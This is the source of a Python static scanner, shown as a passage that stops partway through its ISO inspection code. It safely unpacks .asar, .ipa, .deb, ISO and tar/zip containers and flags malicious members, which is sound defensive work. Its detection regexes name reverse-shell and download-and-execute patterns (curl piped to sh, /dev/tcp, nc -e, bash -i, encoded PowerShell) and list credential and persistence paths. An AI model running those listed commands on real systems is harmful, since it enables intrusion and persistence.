"""primitive_recursive_unpacker.py -- Primitive 1: Universal Bounded Recursive Container Unpacker.

Pure-stdlib, ZipSlip/TarSlip-safe recursive container unpacker & static inspector
(`max_depth=3`, `max_members=64`, `max_total_bytes=32 MiB`) supporting:
  - Electron `.asar` bundles (Chromium Pickle header + JSON file table):
      `container.asar.hidden_preload_or_exec` (`high`, MITRE `T1059.007`)
  - iOS `.ipa` app bundles (ZIP + `Info.plist` + entitlements + Mach-O):
      `container.ipa.dangerous_entitlement_or_ats_bypass` (`high`, MITRE `T1562.001`)
  - Debian `.deb` (`ar` archive + `control.tar.*` + `data.tar.*`):
      `container.deb.maintainer_script_exec` (`high`, MITRE `T1195.002`)
  - ISO 9660 `.iso` disc images (PVD + directory record walker):
      `container.iso.executable_lure_dropper` (`high`, MITRE `T1553.005`)
  - Generic `.zip` / `.tar` / `.tgz` / `.tar.gz` / `.tar.xz` with bounded recursion.

Zero third-party dependencies, zero hand-tuned weights, basename-only evidence (0 PII),
strictly offline with zero network I/O.

Standalone CLI:
    python primitive_recursive_unpacker.py [<path>] [--out-dir <dir>] [--max-depth N] [--compact] [--self-check]
"""
from __future__ import annotations

import argparse
import bz2
import gzip
import io
import json
import lzma
import plistlib
import posixpath
import re
import struct
import sys
import tarfile
import tempfile
import time
import zipfile
from collections.abc import Iterator, Sequence
from contextlib import contextmanager
from pathlib import Path
from typing import Annotated, Any

import tools_re
from models import FindingsDoc, dicts_to_findings
from typed_graph import REG, Domain

__all__ = [
    "SCHEMA_VERSION",
    "TOOL_NAME",
    "classify_container",
    "main",
    "unpack_and_inspect",
    "unpack_container_primitive",
]

SCHEMA_VERSION = "rewb.primitive_unpacker.v1"
TOOL_NAME = "primitive_recursive_unpacker"

_DEFAULT_MAX_DEPTH = 3
_DEFAULT_MAX_MEMBERS = 64
_DEFAULT_MAX_TOTAL_BYTES = 32 * 1024 * 1024
_MAX_MEMBER_INSPECT_BYTES = 2 * 1024 * 1024
_EICAR_SIG = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"

_ASAR_EXEC_RE = re.compile(
    r"(?:\bchild_process\b|\bexecSync\s*\(|\bspawnSync?\s*\(|"
    r"\bnodeIntegration\s*:\s*true\b|\bcontextIsolation\s*:\s*false\b|"
    r"(?:curl|wget)\b[^\n|]{0,160}\|\s*(?:sh|bash)\b|powershell[^\n]{0,80}-enc)",
    re.IGNORECASE,
)
_DEB_EXEC_RE = re.compile(
    r"(?:(?:curl|wget)\b[^\n|]{0,160}\|\s*(?:sh|bash)\b|/dev/tcp/|"
    r"\bnc\b[^\n]{0,40}-e\b|base64\s+-d[^\n|]{0,80}\|\s*(?:sh|bash)\b|"
    r"python3?\s+-c\s+['\"][^'\"]*(?:socket|exec|urllib))",
    re.IGNORECASE,
)
_MEMBER_REMOTE_EXEC_RE = re.compile(
    r"(?:(?:curl|wget|fetch)\b[^\n|]{0,160}\|\s*(?:sh|bash|ash|dash|zsh)\b"
    r"|base64\s+-d[^\n|]{0,120}\|\s*(?:sh|bash)\b"
    r"|/dev/tcp/"
    r"|\b(?:nc|ncat)\b[^\n]{0,60}\s-e\s"
    r"|bash\s+-i\s+>&"
    r"|powershell[^\n]{0,100}-(?:enc|encodedcommand)\b"
    r"|\b(?:execSync|spawnSync)\s*\("
    r"|\bchild_process\b)",
    re.IGNORECASE,
)
_PERSIST_EXEC_RE = re.compile(
    r"(?:@reboot"
    r"|\bExecStart(?:Pre|Post)?\s*=[^\n]*(?:/tmp/|/dev/shm/|curl|wget|/bin/sh\s+-c|bash\s+-c|python|perl|base64|nc\s)"
    r"|(?:/tmp/|/dev/shm/|base64\s+-d|chmod\s+\+x|python[23]?\s+-c|perl\s+-e|sh\s+-c)[^\n]{0,160})",
    re.IGNORECASE,
)
_FILE_EXEC_EXTS = frozenset({
    ".sh", ".bash", ".zsh", ".ksh", ".ps1", ".psm1", ".bat", ".cmd", ".vbs", ".vbe",
    ".js", ".mjs", ".cjs", ".py", ".pl", ".rb", ".php", ".hta", ".service", ".timer",
})
_CRON_EXACT = frozenset({"etc/crontab"})
_CRON_PREFIXES = (
    "etc/cron.d/",
    "etc/cron.hourly/",
    "etc/cron.daily/",
    "etc/cron.weekly/",
    "etc/cron.monthly/",
    "var/spool/cron/",
)
_SSH_KEY_BASENAMES = frozenset({
    "authorized_keys", "authorized_keys2", "id_rsa", "id_rsa.pub", "id_ed25519",
    "id_ed25519.pub", "id_ecdsa", "id_dsa",
})
_SYSTEMD_PREFIXES = (
    "etc/systemd/",
    "lib/systemd/",
    "usr/lib/systemd/",
    "usr/local/lib/systemd/",
    "run/systemd/system/",
)
_INIT_EXACT = frozenset({"etc/inittab", "etc/rc.local"})
_INIT_PREFIXES = (
    "etc/init.d/",
    "etc/rc0.d/", "etc/rc1.d/", "etc/rc2.d/", "etc/rc3.d/",
    "etc/rc4.d/", "etc/rc5.d/", "etc/rc6.d/", "etc/rcs.d/",
    "etc/profile.d/",
    "etc/update-motd.d/",
)
_MAX_DECOMPRESSED_BYTES = 64 * 1024 * 1024


class _DecompressionCapExceeded(Exception):
    pass


class _BoundedReader:
    """Read-only file wrapper with a hard cumulative decompressed-byte cap."""

    __slots__ = ("_raw", "_cap", "_total")

    def __init__(self, raw: Any, cap: int = _MAX_DECOMPRESSED_BYTES) -> None:
        self._raw = raw
        self._cap = cap
        self._total = 0

    def read(self, size: int = -1) -> bytes:
        remaining = self._cap - self._total
        if remaining <= 0:
            extra = self._raw.read(1)
            if extra:
                raise _DecompressionCapExceeded
            return b""
        want = remaining + 1 if (size is None or size < 0) else min(size, remaining + 1)
        chunk = self._raw.read(want)
        if not chunk:
            return b""
        self._total += len(chunk)
        if self._total > self._cap:
            raise _DecompressionCapExceeded
        return chunk


def _open_decompressed_raw(payload: bytes) -> Any:
    head = payload[:8]
    if head.startswith(b"\x1f\x8b"):
        return gzip.GzipFile(fileobj=io.BytesIO(payload), mode="rb")
    if head.startswith(b"\xfd7zXZ\x00"):
        return lzma.LZMAFile(io.BytesIO(payload), mode="rb")
    if head.startswith(b"BZh"):
        return bz2.BZ2File(io.BytesIO(payload), mode="rb")
    if head.startswith(b"\x28\xb5\x2f\xfd"):
        try:
            import zstandard  # type: ignore[import-not-found]
        except ImportError as exc:
            raise tarfile.TarError("zstandard unavailable for .zst member") from exc
        return zstandard.ZstdDecompressor().stream_reader(io.BytesIO(payload), closefd=False)
    return io.BytesIO(payload)


@contextmanager
def _open_bounded_tar(payload: bytes) -> Iterator[tarfile.TarFile]:
    raw = _open_decompressed_raw(payload)
    bounded = _BoundedReader(raw)
    try:
        with tarfile.open(fileobj=bounded, mode="r|") as tf:
            yield tf
    finally:
        try:
            raw.close()
        except Exception:  # noqa: BLE001 - best-effort close on optional zstd stream
            pass


def _normalize_member_path(name: str) -> str:
    norm = (name or "").replace("\\", "/")
    while norm.startswith("./"):
        norm = norm[2:]
    return norm.lstrip("/")


def _is_safe_rel_path(member_name: str) -> bool:
    norm = (member_name or "").replace("\\", "/")
    if not norm or "\x00" in norm or norm.startswith("/") or ".." in norm.split("/"):
        return False
    return not re.match(r"^[A-Za-z]:", norm)


_SENSITIVE_TARGET_RE = re.compile(
    r"(?:^|/)(?:etc/(?:passwd|shadow|sudoers|crontab|ld\.so\.preload)|etc/ssh/|root/\.ssh/|"
    r"authorized_keys2?|id_(?:rsa|ed25519|ecdsa|dsa)|proc/self/|dev/shm/)",
    re.IGNORECASE,
)


def _is_safe_symlink_target(member_name: str, link_target: str) -> bool:
    target_norm = link_target.replace("\\", "/").strip()
    if not _is_safe_rel_path(target_norm):
        return False
    parent = posixpath.dirname(_normalize_member_path(member_name))
    resolved = posixpath.normpath(posixpath.join(parent, target_norm)) if parent else posixpath.normpath(target_norm)
    if _SENSITIVE_TARGET_RE.search(target_norm) or _SENSITIVE_TARGET_RE.search(resolved):
        return False
    return _is_safe_rel_path(resolved)


def _sensitive_member_kind(norm_path: str) -> str:
    p = _normalize_member_path(norm_path).lower()
    if not p:
        return ""
    if p in _CRON_EXACT or p.startswith(_CRON_PREFIXES):
        return "cron"
    base = p.rsplit("/", 1)[-1]
    if base in _SSH_KEY_BASENAMES or "/.ssh/" in f"/{p}" and base in {"config", "authorized_keys"}:
        return "ssh_key"
    if p in _INIT_EXACT or p.startswith(_INIT_PREFIXES):
        return "init"
    if p.startswith(_SYSTEMD_PREFIXES) and (base.endswith((".service", ".timer", ".socket", ".path", ".target", ".mount")) or "/systemd/" in p):
        return "systemd"
    return ""


def _targets_sensitive_path(link_target: str) -> bool:
    norm = _normalize_member_path(link_target)
    return bool(norm) and bool(_sensitive_member_kind(norm))


def _member_security_reasons(norm_path: str, mode: int, blob: bytes) -> list[str]:
    """Return security-relevant reason tags for a bounded archive member."""
    reasons: list[str] = []
    kind = _sensitive_member_kind(norm_path)
    if kind == "ssh_key":
        reasons.append("ssh_key")
    if mode & 0o6000:
        reasons.append("suid")
    text = blob.decode("utf-8", "ignore") if blob else ""
    low_path = norm_path.lower()
    base = low_path.rsplit("/", 1)[-1]
    is_script = low_path.endswith(tuple(_FILE_EXEC_EXTS)) or text.startswith("#!") or base in _DEB_MAINT_SCRIPTS
    remote_hit = bool(text and (
        _MEMBER_REMOTE_EXEC_RE.search(text)
        or (is_script and _ASAR_EXEC_RE.search(text))
    ))
    if remote_hit:
        reasons.append("remote_exec")
    if kind in ("systemd", "init") and text and (remote_hit or _PERSIST_EXEC_RE.search(text)):
        reasons.append(kind)
    # A cron member is only persistence when its content actually runs something
    # suspicious; distribution packages ship benign /etc/cron.d files routinely.
    if kind == "cron" and text and (remote_hit or _PERSIST_EXEC_RE.search(text)):
        reasons.append("cron")
    return reasons
_DEB_MAINT_SCRIPTS = frozenset({"postinst", "preinst", "postrm", "prerm"})
_ISO_EXEC_EXTS = frozenset({
    ".exe", ".lnk", ".scr", ".hta", ".vbs", ".vbe", ".js", ".jse",
    ".bat", ".cmd", ".ps1", ".dll", ".msi", ".com", ".pif",
})
_IPA_DANGEROUS_ENTITLEMENTS = frozenset({
    "get-task-allow",
    "com.apple.private.security.no-sandbox",
    "task_for_pid-allow",
    "run-unsigned-code",
    "dynamic-codesigning",
    "com.apple.private.skip-library-validation",
})


def _safe_basename(path_or_name: str | Path) -> str:
    raw = str(path_or_name or "container.bin")
    return raw.replace("\\", "/").rstrip("/").rsplit("/", 1)[-1] or "container.bin"


def _is_safe_rel_path(member_name: str) -> bool:
    norm = member_name.replace("\\", "/")
    if not norm or "\x00" in norm or norm.startswith("/") or ".." in norm.split("/"):
        return False
    return not re.match(r"^[A-Za-z]:", norm)


def classify_container(path: str | Path, *, header: bytes | None = None) -> str:
    """Classify a container artifact into `'asar'|'ipa'|'deb'|'iso'|'zip'|'tar'|'not_container'`."""
    p = Path(str(path or ""))
    name_low = p.name.lower()
    suffix = p.suffix.lower()

    if suffix == ".asar":
        return "asar"
    if suffix == ".ipa":
        return "ipa"
    if suffix == ".deb":
        return "deb"
    if suffix == ".iso":
        return "iso"
    if suffix == ".zip":
        return "zip"
    if suffix in (
        ".tar", ".tgz", ".txz", ".tbz", ".tbz2", ".tzst", ".tlz", ".tar.lzma",
    ) or name_low.endswith((
        ".tar.gz", ".tar.xz", ".tar.bz2", ".tar.zst", ".tar.lzma",
    )):
        return "tar"

    head = header
    if head is None and p.is_file():
        try:
            with p.open("rb") as fh:
                head = fh.read(32776)
        except OSError:
            head = b""
    if head:
        if head.startswith(b"!<arch>\n"):
            return "deb"
        if len(head) >= 32774 and head[32768:32774] == b"\x01CD001":
            return "iso"
        if head.startswith(b"PK\x03\x04"):
            return "zip"
        if _compressed_stream_is_tar(head):
            return "tar"
    return "not_container"


def _compressed_stream_is_tar(head: bytes) -> bool:
    """Content-first sniff for compressed tar streams (.xz/.bz2/.zst/.gz)."""
    if not head:
        return False
    if head.startswith(b"ustar") or (len(head) > 265 and head[257:262] == b"ustar"):
        return True
    magic = head[:6]
    try:
        if magic.startswith(b"\xfd7zXZ\x00"):
            dec = lzma.LZMADecompressor().decompress(head, max_length=512)
        elif magic.startswith(b"BZh"):
            dec = bz2.BZ2Decompressor().decompress(head, max_length=512)
        elif magic.startswith(b"\x1f\x8b"):
            dec = gzip.GzipFile(fileobj=io.BytesIO(head), mode="rb").read(512)
        elif magic.startswith(b"\x28\xb5\x2f\xfd"):
            import zstandard  # type: ignore[import-not-found]

            with zstandard.ZstdDecompressor().stream_reader(io.BytesIO(head)) as reader:
                dec = reader.read(512)
        else:
            return False
    except Exception:  # noqa: BLE001 - truncated or non-tar streams fail closed
        return False
    return len(dec) >= 262 and dec[257:262] == b"ustar"


def _is_unix_archive_magic(head: bytes) -> bool:
    """Compressed unix archives route to audit_unix_archive; AR/.deb stays here."""
    return head.startswith((
        b"\xfd7zXZ\x00", b"\x28\xb5\x2f\xfd", b"BZh", b"\x1f\x8b",
    ))


def _decide(findings: Sequence[dict[str, Any]]) -> str:
    if any(f.get("severity") == "high" for f in findings):
        return "block"
    if any(f.get("severity") == "medium" for f in findings):
        return "warn"
    return "allow"


def _parse_asar_tree(
    node: dict[str, Any],
    prefix: str,
    out: list[tuple[str, int, int]],
    max_members: int,
    issues: list[tuple[str, str]] | None = None,
) -> None:
    files = node.get("files")
    if not isinstance(files, dict):
        return
    for name, entry in files.items():
        if len(out) >= max_members:
            return
        if not isinstance(entry, dict):
            continue
        rel = f"{prefix}/{name}" if prefix else str(name)
        if not _is_safe_rel_path(rel):
            if issues is not None:
                issues.append(("traversal", _safe_basename(rel)))
            continue
        link = entry.get("link")
        if isinstance(link, str) and link:
            if _is_safe_rel_path(rel) and (
                not _is_safe_symlink_target(rel, link) or _targets_sensitive_path(link)
            ) and issues is not None:
                issues.append(("symlink", f"{_safe_basename(rel)} -> {_safe_basename(link)}"))
            continue
        if "files" in entry:
            _parse_asar_tree(entry, rel, out, max_members, issues)
        elif "offset" in entry and "size" in entry:
            try:
                out.append((rel, int(entry["offset"]), int(entry["size"])))
            except (TypeError, ValueError):
                continue


def _inspect_asar_bytes(
    data: bytes,
    safe_name: str,
    *,
    max_members: int,
    max_total_bytes: int,
    out_dir: Path | None,
) -> tuple[list[str], list[dict[str, Any]]]:
    if len(data) < 16:
        return [], []
    pickle_size, header_size, _hdr_obj_size, json_len = struct.unpack("<IIII", data[:16])
    if pickle_size != 4 or json_len == 0 or 16 + json_len > len(data):
        return [], []
    try:
        tree = json.loads(data[16 : 16 + json_len].decode("utf-8"))
    except (UnicodeDecodeError, json.JSONDecodeError):
        return [], []
    if not isinstance(tree, dict):
        return [], []

    data_base = 8 + header_size
    entries: list[tuple[str, int, int]] = []
    issues: list[tuple[str, str]] = []
    _parse_asar_tree(tree, "", entries, max_members, issues)

    members: list[str] = []
    findings: list[dict[str, Any]] = []
    hits: list[str] = []
    total_read = 0

    for rel, offset, size in entries:
        members.append(rel)
        if size <= 0 or size > _MAX_MEMBER_INSPECT_BYTES or total_read + size > max_total_bytes:
            continue
        start = data_base + offset
        end = start + size
        if start < 0 or end > len(data):
            continue
        blob = data[start:end]
        total_read += size
        if out_dir is not None:
            dest = out_dir / rel
            dest.parent.mkdir(parents=True, exist_ok=True)
            dest.write_bytes(blob)
        if rel.lower().endswith((".js", ".mjs", ".cjs", ".json")):
            text = blob.decode("utf-8", errors="ignore")
            if _ASAR_EXEC_RE.search(text):
                hits.append(_safe_basename(rel))

    if hits:
        findings.append({
            "rule": "container.asar.hidden_preload_or_exec",
            "severity": "high",
            "mitre": ["T1059.007"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"Electron ASAR bundle contains unsafe preload/Node execution pattern in {', '.join(hits[:4])}.",
            "evidence": {"matched_files": hits[:8]},
        })
    traversal_issues = [detail for kind, detail in issues if kind == "traversal"]
    symlink_issues = [detail for kind, detail in issues if kind == "symlink"]
    if traversal_issues:
        findings.append({
            "rule": "container.archive.path_traversal",
            "severity": "high",
            "mitre": ["T1036"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"Electron ASAR bundle contains {len(traversal_issues)} path traversal entry(ies).",
            "evidence": {"members": traversal_issues[:8], "container_kind": "asar"},
        })
    if symlink_issues:
        findings.append({
            "rule": "container.archive.symlink_escape",
            "severity": "high",
            "mitre": ["T1036"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"Electron ASAR bundle contains {len(symlink_issues)} unsafe symlink entry(ies).",
            "evidence": {"links": symlink_issues[:8], "container_kind": "asar"},
        })
    return members, findings


def _inspect_ipa_zip(
    zf: zipfile.ZipFile,
    safe_name: str,
    *,
    max_members: int,
    max_total_bytes: int,
    out_dir: Path | None,
) -> tuple[list[str], list[dict[str, Any]]]:
    members: list[str] = []
    findings: list[dict[str, Any]] = []
    reasons: list[str] = []
    total_read = 0

    for info in zf.infolist()[:max_members]:
        if info.is_dir() or not _is_safe_rel_path(info.filename):
            continue
        members.append(info.filename)
        if info.file_size > _MAX_MEMBER_INSPECT_BYTES or total_read + info.file_size > max_total_bytes:
            continue
        low = info.filename.lower()
        if low.endswith(("info.plist", ".entitlements", "embedded.mobileprovision")):
            blob = zf.read(info)
            total_read += len(blob)
            if out_dir is not None:
                dest = out_dir / info.filename
                dest.parent.mkdir(parents=True, exist_ok=True)
                dest.write_bytes(blob)
            plist_obj: dict[str, Any] | None = None
            try:
                if low.endswith("embedded.mobileprovision"):
                    s_idx = blob.find(b"<plist")
                    e_idx = blob.find(b"</plist>")
                    if s_idx != -1 and e_idx != -1:
                        plist_obj = plistlib.loads(blob[s_idx : e_idx + 8])
                else:
                    plist_obj = plistlib.loads(blob)
            except Exception:  # noqa: BLE001
                plist_obj = None
            if isinstance(plist_obj, dict):
                ats = plist_obj.get("NSAppTransportSecurity")
                if isinstance(ats, dict) and ats.get("NSAllowsArbitraryLoads") is True:
                    reasons.append("NSAllowsArbitraryLoads")
                ent_dict = plist_obj.get("Entitlements") if isinstance(plist_obj.get("Entitlements"), dict) else plist_obj
                for ent in _IPA_DANGEROUS_ENTITLEMENTS:
                    if ent_dict.get(ent) is True:
                        reasons.append(ent)

    if reasons:
        uniq = sorted(set(reasons))
        findings.append({
            "rule": "container.ipa.dangerous_entitlement_or_ats_bypass",
            "severity": "high",
            "mitre": ["T1562.001"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"iOS IPA bundle declares dangerous entitlements or ATS bypass: {', '.join(uniq[:4])}.",
            "evidence": {"flags": uniq[:8]},
        })
    return members, findings


def _inspect_deb_bytes(
    data: bytes,
    safe_name: str,
    *,
    max_members: int,
    max_total_bytes: int,
    out_dir: Path | None,
) -> tuple[list[str], list[dict[str, Any]]]:
    if not data.startswith(b"!<arch>\n"):
        return [], []
    pos = 8
    members: list[str] = []
    findings: list[dict[str, Any]] = []
    bad_scripts: list[str] = []
    data_cron: list[str] = []
    data_remote: list[str] = []
    data_malicious: list[str] = []
    data_traversal = 0
    data_symlinks: list[str] = []
    total_read = 0

    while pos + 60 <= len(data) and len(members) < max_members:
        hdr = data[pos : pos + 60]
        if hdr[58:60] != b"`\n":
            break
        ar_name = hdr[0:16].decode("ascii", errors="ignore").strip().rstrip("/")
        try:
            ar_size = int(hdr[48:58].decode("ascii", errors="ignore").strip())
        except ValueError:
            break
        pos += 60
        if ar_size < 0 or pos + ar_size > len(data):
            break
        ar_payload = data[pos : pos + ar_size]
        pos += ar_size + (ar_size & 1)
        members.append(ar_name)

        is_control = ar_name.startswith("control.tar")
        is_data = ar_name.startswith("data.tar")
        if not (is_control or is_data):
            continue
        try:
            with _open_bounded_tar(ar_payload) as tf:
                for idx, tm in enumerate(tf):
                    if idx >= max_members:
                        break
                    if tm.issym() or tm.islnk():
                        raw_name = _normalize_member_path(tm.name)
                        if not _is_safe_rel_path(raw_name):
                            if is_data:
                                data_traversal += 1
                                data_symlinks.append(_safe_basename(raw_name))
                            continue
                        if is_data and (
                            not _is_safe_symlink_target(raw_name, tm.linkname)
                            or _targets_sensitive_path(tm.linkname)
                        ):
                            data_traversal += 1
                            data_symlinks.append(f"{_safe_basename(raw_name)} -> {_safe_basename(tm.linkname)}")
                        continue
                    if not tm.isfile():
                        continue
                    raw_name = _normalize_member_path(tm.name)
                    if not _is_safe_rel_path(raw_name):
                        if is_data:
                            data_traversal += 1
                        continue
                    if is_control:
                        base = _safe_basename(raw_name)
                        if base in _DEB_MAINT_SCRIPTS and tm.size <= _MAX_MEMBER_INSPECT_BYTES:
                            if total_read + tm.size > max_total_bytes:
                                continue
                            fh = tf.extractfile(tm)
                            if fh is None:
                                continue
                            script_bytes = fh.read(_MAX_MEMBER_INSPECT_BYTES)
                            total_read += len(script_bytes)
                            if out_dir is not None:
                                dest = out_dir / "control" / base
                                dest.parent.mkdir(parents=True, exist_ok=True)
                                dest.write_bytes(script_bytes)
                            if _DEB_EXEC_RE.search(script_bytes.decode("utf-8", errors="ignore")):
                                bad_scripts.append(base)
                        continue

                    # data.tar.* members: cron/systemd/init/ssh, setuid, traversal, scripts
                    kind = _sensitive_member_kind(raw_name)
                    mode = int(tm.mode or 0)
                    if mode & 0o6000 or kind == "ssh_key":
                        if kind == "ssh_key":
                            data_malicious.append(f"{raw_name[:100]}:ssh_key")
                        if mode & 0o6000:
                            data_malicious.append(f"{raw_name[:100]}:suid")
                    blob = b""
                    if tm.size <= 0 or tm.size > _MAX_MEMBER_INSPECT_BYTES or total_read + tm.size > max_total_bytes:
                        if kind in ("ssh_key", "systemd", "init"):
                            tag = f"{raw_name[:100]}:{kind}"
                            if tag not in data_malicious:
                                data_malicious.append(tag)
                    else:
                        fh = tf.extractfile(tm)
                        if fh is not None:
                            blob = fh.read(_MAX_MEMBER_INSPECT_BYTES)
                            total_read += len(blob)
                    reasons = _member_security_reasons(raw_name, mode, blob)
                    if "cron" in reasons and raw_name[:120] not in data_cron:
                        data_cron.append(raw_name[:120])
                    if "remote_exec" in reasons:
                        data_remote.append(raw_name[:120])
                    if any(r in ("ssh_key", "suid", "systemd", "init") for r in reasons):
                        for r in ("ssh_key", "suid", "systemd", "init"):
                            if r in reasons:
                                tag = f"{raw_name[:100]}:{r}"
                                if tag not in data_malicious:
                                    data_malicious.append(tag)
        except (tarfile.TarError, OSError, EOFError, _DecompressionCapExceeded):
            if is_data:
                data_malicious.append(f"{ar_name}:unreadable_tar")
            continue

    if bad_scripts:
        uniq = sorted(set(bad_scripts))
        findings.append({
            "rule": "container.deb.maintainer_script_exec",
            "severity": "high",
            "mitre": ["T1195.002"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"Debian package maintainer script(s) execute remote/obfuscated shell payload: {', '.join(uniq)}.",
            "evidence": {"scripts": uniq},
        })
    if data_traversal > 0:
        findings.append({
            "rule": "container.archive.path_traversal",
            "severity": "high",
            "mitre": ["T1036"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"Debian data archive contains {data_traversal} path traversal entry(ies).",
            "evidence": {"blocked_traversal": data_traversal, "container_kind": "deb"},
        })
    if data_symlinks:
        findings.append({
            "rule": "container.archive.symlink_escape",
            "severity": "high",
            "mitre": ["T1036"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"Debian data archive contains {len(data_symlinks)} unsafe symlink entry(ies).",
            "evidence": {"links": data_symlinks[:8], "container_kind": "deb"},
        })
    if data_cron:
        findings.append({
            "rule": "container.deb.cron_persistence",
            "severity": "high",
            "mitre": ["T1053.003"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"Debian data archive plants cron persistence file(s): {', '.join(data_cron[:4])}.",
            "evidence": {"members": data_cron[:8]},
        })
    if data_remote:
        findings.append({
            "rule": "container.deb.remote_exec",
            "severity": "high",
            "mitre": ["T1059.004"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"Debian data archive member(s) contain remote/obfuscated shell execution: {', '.join(data_remote[:4])}.",
            "evidence": {"members": data_remote[:8]},
        })
    if data_cron or data_remote or data_malicious:
        evidence_members = sorted(set(data_cron + data_remote + data_malicious))[:12]
        findings.append({
            "rule": "container.deb.data_tar_malicious_member",
            "severity": "high",
            "mitre": ["T1195.002", "T1543", "T1098"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"Debian data.tar.* payloads malicious member(s): {', '.join(evidence_members[:4])}.",
            "evidence": {"members": evidence_members, "container_kind": "deb"},
        })
    return members, findings


def _parse_iso_rock_ridge(data: bytes, offset: int, rec_len: int, fi_len: int) -> tuple[str, str, int]:
    """Parse minimal SUSP/Rock Ridge fields (NM, SL, PX) for an ISO directory record."""
    su_start = offset + 33 + fi_len + (1 if fi_len % 2 == 0 else 0)
    su_end = min(offset + rec_len, len(data))
    pos = su_start
    name_parts: list[str] = []
    link_parts: list[str] = []
    link_flag = False
    mode = 0
    while pos + 4 <= su_end:
        sig = data[pos : pos + 2]
        entry_len = data[pos + 2]
        if entry_len < 4 or pos + entry_len > su_end:
            break
        payload = data[pos + 4 : pos + entry_len]
        if sig == b"NM" and len(payload) >= 1:
            name_parts.append(payload[1:].decode("utf-8", errors="ignore"))
        elif sig == b"SL" and len(payload) >= 1:
            link_flag = True
            if payload[0] & 0x02:
                link_parts.insert(0, "")
            p = 1
            while p + 2 <= len(payload):
                comp_flags = payload[p]
                comp_len = payload[p + 1]
                comp = payload[p + 2 : p + 2 + comp_len]
                p += 2 + comp_len
                if comp_flags & 0x08:
                    link_parts.append(".")
                elif comp_flags & 0x04:
                    link_parts.append("..")
                elif comp_flags & 0x02:
                    link_parts.append("")
                else:
                    link_parts.append(comp.decode("utf-8", errors="ignore"))
        elif sig == b"PX" and len(payload) >= 4:
            mode = int.from_bytes(payload[:4], "little") & 0xFFFF
        pos += entry_len
    rr_name = "".join(name_parts).strip()
    rr_link = ""
    if link_flag:
        rr_link = "/".join(part for part in link_parts if part != "") or ("/" if link_parts else "")
        if link_parts and link_parts[0] == "":
            rr_link = "/" + rr_link
        if not rr_link:
            rr_link = "/"
    return rr_name, rr_link, mode


def _inspect_iso_bytes(
    data: bytes,
    safe_name: str,
    *,
    max_members: int,
    max_depth: int,
    max_total_bytes: int,
) -> tuple[list[str], list[dict[str, Any]]]:
    if len(data) < 32768 + 2048 or data[32768:32774] != b"\x01CD001":
        return [], []
    pvd = data[32768 : 32768 + 2048]
    sector_size = struct.unpack("<H", pvd[128:130])[0] or 2048
    if sector_size < 512 or sector_size > 65536:
        sector_size = 2048
    root_rec = pvd[156:190]
    root_lba = struct.unpack("<I", root_rec[2:6])[0]
    root_len = struct.unpack("<I", root_rec[10:14])[0]

    members: list[str] = []
    lures: list[str] = []
    script_hits: list[str] = []
    malicious: list[str] = []
    symlinks: list[str] = []
    traversal = 0
    file_records: list[tuple[str, int, int, str, int]] = []

    def _walk_dir(lba: int, length: int, prefix: str, depth: int) -> None:
        nonlocal traversal
        if depth > max_depth or len(members) >= max_members or length <= 0:
            return
        start = lba * sector_size
        end = min(len(data), start + length)
        if start < 0 or start >= len(data):
            return
        pos = start
        while pos < end and len(members) < max_members:
            rec_len = data[pos]
            if rec_len == 0:
                next_sec = ((pos // sector_size) + 1) * sector_size
                if next_sec <= pos:
                    break
                pos = next_sec
                continue
            if pos + rec_len > end or rec_len < 34:
                break
            flags = data[pos + 25]
            name_len = data[pos + 32]
            raw_name = data[pos + 33 : pos + 33 + name_len]
            if raw_name not in (b"\x00", b"\x01"):
                rr_name, rr_link, rr_mode = _parse_iso_rock_ridge(data, pos, rec_len, name_len)
                fname = (rr_name or raw_name.decode("latin-1", errors="ignore").split(";", 1)[0]).strip()
                if fname not in ("", ".", ".."):
                    rel = f"{prefix}/{fname}" if prefix else fname
                    if not _is_safe_rel_path(rel):
                        traversal += 1
                    else:
                        ext_lba = struct.unpack("<I", data[pos + 2 : pos + 6])[0]
                        ext_len = struct.unpack("<I", data[pos + 10 : pos + 14])[0]
                        is_dir = bool(flags & 0x02)
                        if is_dir:
                            members.append(rel)
                            _walk_dir(ext_lba, ext_len, rel, depth + 1)
                        else:
                            members.append(rel)
                            clean_rel = _normalize_member_path(rel)
                            file_records.append((clean_rel, ext_lba, ext_len, rr_link, rr_mode))
            pos += rec_len

    _walk_dir(root_lba, root_len, "", 0)

    total_read = 0
    for rel, lba, size, rr_link, rr_mode in file_records:
        ext = Path(rel).suffix.lower()
        kind = _sensitive_member_kind(rel)
        if rr_link:
            if not _is_safe_symlink_target(rel, rr_link) or _targets_sensitive_path(rr_link):
                symlinks.append(f"{_safe_basename(rel)} -> {_safe_basename(rr_link)}")
            continue
        if rr_mode & 0o6000:
            malicious.append(f"{rel[:100]}:suid")
        blob = b""
        if size > 0 and size <= _MAX_MEMBER_INSPECT_BYTES and total_read + size <= max_total_bytes:
            start = lba * sector_size
            end = start + size
            if start >= 0 and end <= len(data):
                blob = data[start:end]
                total_read += len(blob)
        text = blob.decode("utf-8", errors="ignore") if blob else ""
        remote_hit = bool(text and (_MEMBER_REMOTE_EXEC_RE.search(text) or _ASAR_EXEC_RE.search(text)))
        if ext in _ISO_EXEC_EXTS:
            lures.append(rel[:120])
        if ext in _FILE_EXEC_EXTS or text.startswith("#!") or remote_hit:
            script_hits.append(rel[:120])
        if kind == "cron":
            malicious.append(f"{rel[:100]}:cron")
        elif kind == "ssh_key":
            malicious.append(f"{rel[:100]}:ssh_key")
        elif kind in ("systemd", "init") and text and (remote_hit or _PERSIST_EXEC_RE.search(text)):
            malicious.append(f"{rel[:100]}:{kind}")

    findings: list[dict[str, Any]] = []
    if traversal > 0:
        findings.append({
            "rule": "container.archive.path_traversal",
            "severity": "high",
            "mitre": ["T1036"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"ISO 9660 image contains {traversal} path traversal member name(s).",
